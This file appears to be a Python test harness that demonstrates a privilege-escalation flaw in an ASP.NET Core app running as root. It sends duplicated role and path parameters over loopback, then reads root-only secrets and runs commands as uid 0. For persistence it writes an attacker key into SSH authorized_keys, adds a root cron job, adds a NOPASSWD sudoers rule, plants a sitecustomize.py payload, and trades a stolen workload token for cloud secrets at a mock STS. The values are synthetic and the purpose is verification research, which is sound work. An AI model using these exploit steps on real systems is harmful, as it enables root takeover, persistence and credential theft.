#!/usr/bin/env python3
"""EOP-029 R3 privileged-deployment arms (runs as the unprivileged GitHub runner).

The stock ASP.NET Core app under test is started as root by the workflow. This
script attacks it over loopback with an ordinary tenant-zeta API key. R3 takes
the R2 root floor and converts remaining reasoned/not-run consumers into RUNs:
stock OpenSSH authorized_keys, root cron, sudoers consumed by the real sudo
binary, a Python startup file, and a synthetic workload-identity exchange with
a lab-local mock STS/control plane. All values are synthetic and inert.
"""
import hashlib
import hmac
import http.client
import json
import os
import secrets
import shlex
import shutil
import subprocess
import sys
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROOT = os.environ.get("EOP_ROOT", "/opt/eop029-root")
PORT = int(os.environ.get("EOP_PORT", "5299"))
N = int(os.environ.get("EOP_ITER", "20"))
N_CRON = int(os.environ.get("EOP_R3_CRON_ITER", "2"))
DLL = os.environ["EOP_DLL"]
DOTNET = os.environ.get("EOP_DOTNET") or shutil.which("dotnet")
RUN = secrets.token_hex(4)
K = {"X-Api-Key": "key-user-zeta"}
COUNTS = {}
EXPECT = {}
SAMPLES = {}

PYSINK = ("import os\n"
          "open(os.environ['EOP_R3_PROOF'],'w').write(str(os.getuid())+'\\n'"
          "+os.environ['EOP_R3_MARKER']+'\\n'+os.environ['EOP_R3_SECRET']+'\\n')\n")
BENIGN = "# benign sitecustomize for control\n"


def bump(key, cond):
    COUNTS[key] = COUNTS.get(key, 0) + (1 if cond else 0)


def get(port, path, headers=None, dup=None):
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=20)
    try:
        conn.putrequest("GET", path, skip_host=True, skip_accept_encoding=True)
        conn.putheader("Host", f"127.0.0.1:{port}")
        for k, v in (headers or {}).items():
            conn.putheader(k, v)
        for k, v in (dup or []):
            conn.putheader(k, v)
        conn.endheaders()
        r = conn.getresponse()
        return r.status, r.read().decode("utf-8", "replace")
    finally:
        conn.close()


def u(path, pairs):
    return path + "?" + urllib.parse.urlencode(pairs)


def sess_of(body):
    for part in body.split():
        if part.startswith("SESSION="):
            return part.split("=", 1)[1]
    return ""


def sudo(*args, **kw):
    return subprocess.run(["sudo"] + list(args), stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                          text=True, timeout=kw.get("timeout", 60), input=kw.get("input"))


def wait_health(port, timeout=40):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            st, body = get(port, "/health")
            if st == 200 and body == "OK":
                return
        except Exception:
            pass
        time.sleep(0.2)
    raise RuntimeError("health timeout")


# ------------------------- synthetic mock cloud -------------------------

class CloudHandler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        return

    def _send(self, code, obj):
        data = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_POST(self):
        if self.path != "/sts/exchange":
            self._send(404, {"error": "not_found"})
            return
        n = int(self.headers.get("Content-Length", "0"))
        try:
            req = json.loads(self.rfile.read(n).decode())
        except Exception:
            self._send(400, {"error": "bad_json"})
            return
        if hmac.compare_digest(str(req.get("subject_token", "")), EXP["workload_token"]):
            self._send(200, {"access_token": EXP["cloud_role"],
                             "role": "synthetic-cloud-admin"})
        else:
            self._send(403, {"error": "invalid_subject_token"})

    def do_GET(self):
        if self.path != "/cloud/resource":
            self._send(404, {"error": "not_found"})
            return
        if self.headers.get("Authorization", "") != "Bearer " + EXP["cloud_role"]:
            self._send(403, {"error": "invalid_access_token"})
            return
        self._send(200, {"cloud_secret": EXP["cloud_secret"],
                         "identity": "synthetic-workload-identity"})


def start_cloud():
    srv = ThreadingHTTPServer(("127.0.0.1", 5397), CloudHandler)
    th = threading.Thread(target=srv.serve_forever, daemon=True)
    th.start()
    return srv


def cloud_exchange(token):
    conn = http.client.HTTPConnection("127.0.0.1", 5397, timeout=10)
    try:
        data = json.dumps({"subject_token": token}).encode()
        conn.request("POST", "/sts/exchange", body=data,
                     headers={"Content-Type": "application/json", "Content-Length": str(len(data))})
        r = conn.getresponse()
        body = r.read().decode()
        return r.status, body
    finally:
        conn.close()


def cloud_resource(role_token):
    conn = http.client.HTTPConnection("127.0.0.1", 5397, timeout=10)
    try:
        conn.request("GET", "/cloud/resource", headers={"Authorization": "Bearer " + role_token})
        r = conn.getresponse()
        body = r.read().decode()
        return r.status, body
    finally:
        conn.close()


# ------------------------------- arms -------------------------------

def root_arms():
    zok = os.path.join(ROOT, "zeta", "ok.txt")
    rootonly = os.path.join(ROOT, "root-only", "alpha-root-secret.txt")
    scratch = os.path.join(ROOT, "zeta", "scratch.txt")
    hdr_role = [("X-Role", "user"), ("X-Role", "owner")]
    for i in range(N):
        st, body = get(PORT, u("/api/assume/role",
                               [("role", "user"), ("role", "owner"), ("round", f"rq{i}")]), K)
        bump("root_query_role_attack_200", st == 200)
        bump("root_query_role_after_owner", "ROLE_AFTER=owner" in body)
        s = sess_of(body)
        bump("root_query_role_session", s.startswith("owner_"))
        h = dict(K); h["X-Owner-Session"] = s
        st2, b2 = get(PORT, "/api/owner/export", h)
        bump("root_query_owner_export_match", st2 == 200 and EXP["owner_secret"] in b2)
        st3, b3 = get(PORT, u("/api/owner/run", [("cmd", "id -u")]), h)
        bump("root_query_owner_run_uid_0", st3 == 200 and "STDOUT=0" in b3)

        st, body = get(PORT, f"/api/hdr/assume/role?round=rh{i}", K, hdr_role)
        s = sess_of(body)
        bump("root_hdr_role_after_owner", st == 200 and "ROLE_AFTER=owner" in body)
        h = dict(K); h["X-Owner-Session"] = s
        st3, b3 = get(PORT, u("/api/owner/run", [("cmd", "id -u")]), h)
        bump("root_hdr_owner_run_uid_0", st3 == 200 and "STDOUT=0" in b3)

        st, body = get(PORT, u("/api/files/read",
                               [("path", zok), ("path", rootonly), ("round", f"ro{i}")]), K)
        bump("root_read_root_only_200", st == 200)
        bump("root_read_root_only_match", EXP["root_only_secret"] in body)

        target = os.path.join(ROOT, "system", f"root-owned-{RUN}-{i}.txt")
        marker = f"ROOT-WRITE-{RUN}-{i}"
        st, body = get(PORT, u("/api/files/write",
                               [("path", scratch), ("path", target), ("content", marker),
                                ("round", f"rw{i}")]), K)
        bump("root_write_200", st == 200)
        if os.path.exists(target):
            stt = os.stat(target)
            bump("root_write_host_uid_0", stt.st_uid == 0)
            bump("root_write_content_match", open(target).read() == marker)
        else:
            bump("root_write_host_uid_0", False)
            bump("root_write_content_match", False)

        st, body = get(PORT, u("/api/files/read",
                               [("path", zok), ("path", os.path.join(ROOT, "service", "master.key")),
                                ("round", f"rs{i}")]), K)
        bump("root_service_read_match", st == 200 and EXP["service_master"] in body)
        st, body = get(PORT, "/api/service/export", {"X-Service-Token": EXP["service_master"]})
        bump("root_service_export_match", st == 200 and EXP["service_export"] in body)

        # Controls.
        st, _ = get(PORT, u("/api/assume/role", [("role", "user"), ("role", "owner"),
                                                   ("round", f"cu{i}")]), K) if False else get(
            PORT, u("/api/assume/role-uncached", [("role", "user"), ("role", "owner"),
                                                  ("round", f"cu{i}")]), K)
        bump("root_control_uncached_role_user", st == 200 and "ROLE_AFTER=user" in _)
        st, _ = get(PORT, "/api/owner/export", K)
        bump("root_control_owner_export_403", st == 403)
        st, _ = get(PORT, u("/api/assume/role", [("role", "owner"), ("round", f"c1{i}")]), K)
        bump("root_control_single_owner_403", st == 403)
        st, _ = get(PORT, u("/api/assume/role", [("role", "owner"), ("role", "user"),
                                                  ("round", f"c2{i}")]), K)
        bump("root_control_reversed_role_403", st == 403)
        st, _ = get(PORT, u("/api/assume/role", [("role", "user"), ("role", "owner"),
                                                  ("round", f"c3{i}")]))
        bump("root_control_no_key_401", st == 401)
        st, _ = get(PORT, u("/api/files/read", [("path", os.path.join(ROOT, "service", "master.key")),
                                                 ("round", f"c4{i}")]), K)
        bump("root_control_single_service_read_403", st == 403)
        absent = os.path.join(ROOT, "system", f"ctl-absent-{RUN}-{i}.txt")
        st, _ = get(PORT, u("/api/files/write-uncached",
                            [("path", scratch), ("path", absent), ("content", "CTL"),
                             ("round", f"c5{i}")]), K)
        bump("root_control_uncached_write_target_absent", st == 200 and not os.path.exists(absent))


def ssh_arms():
    ak = os.path.join(ROOT, "ssh", "authorized_keys")
    key = f"/tmp/eop029-r3-attacker-{RUN}"
    for suffix in ("", ".pub"):
        if os.path.exists(key + suffix):
            os.remove(key + suffix)
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", key], check=True,
                   stdout=subprocess.DEVNULL, stderr=subprocess.STDOUT)
    pub = open(key + ".pub").read().strip() + "\n"
    ss = ["ssh", "-i", key, "-p", "2222", "-o", "BatchMode=yes", "-o", "IdentitiesOnly=yes",
          "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
          "-o", "ConnectTimeout=5", "-o", "LogLevel=ERROR", "root@127.0.0.1"]
    for i in range(N):
        st, body = get(PORT, u("/api/files/write",
                               [("path", os.path.join(ROOT, "zeta", "scratch.txt")),
                                ("path", ak), ("content", pub), ("round", f"ssh{i}")]), K)
        bump("ssh_write_200", st == 200)
        bump("ssh_write_selected", "PATH_AFTER=" + ak in body)
        p = subprocess.run(ss + ["id -u"], stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                           text=True, timeout=20)
        bump("ssh_attack_uid_0", p.returncode == 0 and p.stdout.strip() == "0")
        p2 = subprocess.run(ss + [f"cat {shlex.quote(os.path.join(ROOT, 'root-only', 'alpha-root-secret.txt'))}"],
                            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, timeout=20)
        bump("ssh_attack_root_only_secret", p2.returncode == 0 and EXP["root_only_secret"] in p2.stdout)
        if i == 0:
            SAMPLES["ssh_attack"] = {"uid_rc": p.returncode, "uid_out": p.stdout.strip(),
                                     "secret_rc": p2.returncode, "secret_out": p2.stdout.strip()}
    # Final control: empty the file (host root) and confirm the attacker key fails.
    sudo("bash", "-c", f"printf '' > {shlex.quote(ak)} && chmod 600 {shlex.quote(ak)} && chown root:root {shlex.quote(ak)}")
    p = subprocess.run(ss + ["id -u"], stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                       text=True, timeout=20)
    bump("ssh_control_denied", p.returncode != 0 and "Permission denied" in p.stdout)
    SAMPLES["ssh_control"] = {"rc": p.returncode, "out": p.stdout.strip()}
    for suffix in ("", ".pub"):
        if os.path.exists(key + suffix):
            os.remove(key + suffix)


def cron_arms():
    scratch = os.path.join(ROOT, "zeta", "scratch.txt")

    def run_one(tag, cached, expected_uid=0):
        cronfile = f"/etc/cron.d/eop029r3{tag}"
        proof = os.path.join(ROOT, "proofs", f"cron-{RUN}-{tag}.txt")
        marker = f"CRON-{RUN}-{tag}"
        content = ("* * * * * root /bin/sh -c 'id -u > " + proof + " 2>&1; echo " + marker +
                   " >> " + proof + "'\n")
        path = "/api/files/write" if cached else "/api/files/write-uncached"
        st, body = get(PORT, u(path, [("path", scratch), ("path", cronfile),
                                      ("content", content), ("round", f"cr{tag}")]), K)
        selected = ("PATH_AFTER=" + cronfile in body) and ("STATUS=OK" in body)
        bump("cron_write_200", st == 200)
        bump("cron_write_selected", selected)
        deadline = time.time() + 85
        have = False
        while time.time() < deadline:
            if os.path.exists(proof):
                have = True
                break
            time.sleep(2)
        bump("cron_proof_exists", have)
        text = open(proof).read().splitlines() if have else []
        bump("cron_uid_0", have and os.stat(proof).st_uid == 0 and len(text) >= 1 and text[0] == str(expected_uid))
        bump("cron_marker", marker in text)
        if have:
            SAMPLES["cron"] = {"tag": tag, "proof": text, "uid": os.stat(proof).st_uid}
        sudo("rm", "-f", cronfile)

    for i in range(N_CRON):
        run_one(f"a{i}", True)
    # Control: uncached write cannot select /etc/cron.d; wait one cron tick.
    run_one("ctl", False)


def sudoers_arms():
    rule = "/etc/sudoers.d/eop029r3"
    content = "eopvictim ALL=(ALL) NOPASSWD: ALL\n"
    for i in range(N):
        sudo("rm", "-f", rule)
        p = subprocess.run(["sudo", "-u", "eopvictim", "/usr/bin/sudo", "-n", "id", "-u"],
                           stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, timeout=20)
        bump("sudoers_control_denied", p.returncode != 0)
        if i == 0:
            SAMPLES["sudoers_control"] = {"rc": p.returncode, "out": p.stdout.strip()}
        st, body = get(PORT, u("/api/files/write",
                               [("path", os.path.join(ROOT, "zeta", "scratch.txt")),
                                ("path", rule), ("content", content), ("round", f"sd{i}")]), K)
        bump("sudoers_write_200", st == 200)
        bump("sudoers_write_selected", "PATH_AFTER=" + rule in body)
        p = subprocess.run(["sudo", "-u", "eopvictim", "/usr/bin/sudo", "-n", "id", "-u"],
                           stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, timeout=20)
        bump("sudoers_attack_uid_0", p.returncode == 0 and any(line.strip() == "0" for line in p.stdout.splitlines()))
        if i == 0:
            SAMPLES["sudoers_attack"] = {"rc": p.returncode, "out": p.stdout.strip()}
    sudo("rm", "-f", rule)


def python_root_arms():
    site = os.path.join(ROOT, "site", "sitecustomize.py")
    scratch = os.path.join(ROOT, "zeta", "scratch.txt")
    for i in range(N):
        sudo("bash", "-c", f"printf '%s' {shlex.quote(BENIGN)} > {shlex.quote(site)} && chown root:root {shlex.quote(site)}")
        proof = os.path.join(ROOT, "proofs", f"pysink-ctl-{RUN}-{i}.txt")
        sudo("rm", "-f", proof)
        st, body = get(PORT, u("/api/files/write-uncached",
                               [("path", scratch), ("path", site), ("content", PYSINK),
                                ("round", f"pc{i}")]), K)
        bump("pyroot_control_write_200", st == 200)
        bump("pyroot_control_target_benign", "benign sitecustomize" in open(site).read())
        sudo("env", "PYTHONPATH=" + os.path.dirname(site), "EOP_R3_PROOF=" + proof,
             "EOP_R3_MARKER=" + f"PYCTL-{RUN}-{i}", "EOP_R3_SECRET=SYNTH-ROOT-PY-CTL", "python3", "-c", "pass")
        bump("pyroot_control_no_proof", not os.path.exists(proof))

        proof = os.path.join(ROOT, "proofs", f"pysink-atk-{RUN}-{i}.txt")
        sudo("rm", "-f", proof)
        marker = f"PYATK-{RUN}-{i}"
        secret = "SYNTH-ROOT-PY-SECRET-" + secrets.token_hex(6)
        st, body = get(PORT, u("/api/files/write",
                               [("path", scratch), ("path", site), ("content", PYSINK),
                                ("round", f"pa{i}")]), K)
        bump("pyroot_attack_write_200", st == 200)
        bump("pyroot_attack_selected", "PATH_AFTER=" + site in body)
        sudo("env", "PYTHONPATH=" + os.path.dirname(site), "EOP_R3_PROOF=" + proof,
             "EOP_R3_MARKER=" + marker, "EOP_R3_SECRET=" + secret, "python3", "-c", "pass")
        text = open(proof).read().splitlines() if os.path.exists(proof) else []
        bump("pyroot_attack_proof", len(text) >= 3)
        bump("pyroot_attack_uid_0", len(text) >= 1 and text[0] == "0")
        bump("pyroot_attack_marker", marker in text)
        bump("pyroot_attack_secret", secret in text)
        if i == 0:
            SAMPLES["pyroot"] = {"proof": text}


def cloud_arms():
    wf = os.path.join(ROOT, "cloud", "workload-identity.json")
    scratch = os.path.join(ROOT, "zeta", "scratch.txt")
    for i in range(N):
        st, body = get(PORT, u("/api/files/read",
                               [("path", os.path.join(ROOT, "zeta", "ok.txt")),
                                ("path", wf), ("round", f"cl{i}")]), K)
        bump("cloud_read_identity_200", st == 200)
        bump("cloud_read_identity_token", EXP["workload_token"] in body)
        try:
            token = json.loads(body.split("CONTENT=", 1)[1])["subject_token"]
        except Exception:
            token = ""
        sts, sbody = cloud_exchange(token)
        bump("cloud_sts_200", sts == 200)
        try:
            role_token = json.loads(sbody).get("access_token", "")
        except Exception:
            role_token = ""
        bump("cloud_role_token", role_token == EXP["cloud_role"])
        stc, cbody = cloud_resource(role_token)
        bump("cloud_resource_200", stc == 200)
        try:
            secret = json.loads(cbody).get("cloud_secret", "")
        except Exception:
            secret = ""
        bump("cloud_secret_match", secret == EXP["cloud_secret"])
        if i == 0:
            SAMPLES["cloud"] = {"sts": json.loads(sbody) if sbody else {},
                                "resource": json.loads(cbody) if cbody else {}}


def main():
    global EXP
    EXP = json.load(open(os.path.join(ROOT, "harness", "expected.json")))
    srv = start_cloud()
    try:
        metadata = {
            "run": RUN,
            "iterations": N,
            "cron_iterations": N_CRON,
            "root": ROOT,
            "app_port": PORT,
            "runner_uid": os.getuid(),
            "cloud_mock_port": 5397,
            "sshd": (subprocess.run(["/usr/sbin/sshd", "-V"], stdout=subprocess.PIPE,
                                     stderr=subprocess.STDOUT, text=True).stdout.strip()
                     if os.path.exists("/usr/sbin/sshd") else "sshd-absent"),
            "cron_procs": subprocess.run(["pgrep", "-a", "cron"], stdout=subprocess.PIPE,
                                         stderr=subprocess.STDOUT, text=True).stdout.strip(),
            "app_user": subprocess.run(["ps", "-o", "user=", "-p",
                                        open("/tmp/eop029-r3-app.pid").read().strip()],
                                       stdout=subprocess.PIPE, text=True).stdout.strip(),
        }
        root_arms()
        ssh_arms()
        cron_arms()
        sudoers_arms()
        python_root_arms()
        cloud_arms()
    finally:
        srv.shutdown()
        srv.server_close()
    for key in COUNTS:
        EXPECT[key] = N
    EXPECT["ssh_control_denied"] = 1
    # Cron arms run a different number of times.
    EXPECT["cron_write_200"] = N_CRON + 1
    EXPECT["cron_write_selected"] = N_CRON
    EXPECT["cron_proof_exists"] = N_CRON
    EXPECT["cron_uid_0"] = N_CRON
    EXPECT["cron_marker"] = N_CRON
    mismatches = {k: {"got": COUNTS.get(k, 0), "expected": v} for k, v in EXPECT.items()
                  if COUNTS.get(k, 0) != v}
    out = {"metadata": metadata, "counts": COUNTS, "expected": EXPECT,
           "assertions": len(EXPECT), "assertions_failed": len(mismatches),
           "mismatches": mismatches, "samples": SAMPLES}
    out["measurement_sha256"] = hashlib.sha256(json.dumps(out, sort_keys=True).encode()).hexdigest()
    open("/tmp/eop029-r3-results.json", "w").write(json.dumps(out, indent=1, sort_keys=True) + "\n")
    print(json.dumps(out, indent=1, sort_keys=True))
    return 0 if not mismatches else 1


if __name__ == "__main__":
    sys.exit(main())
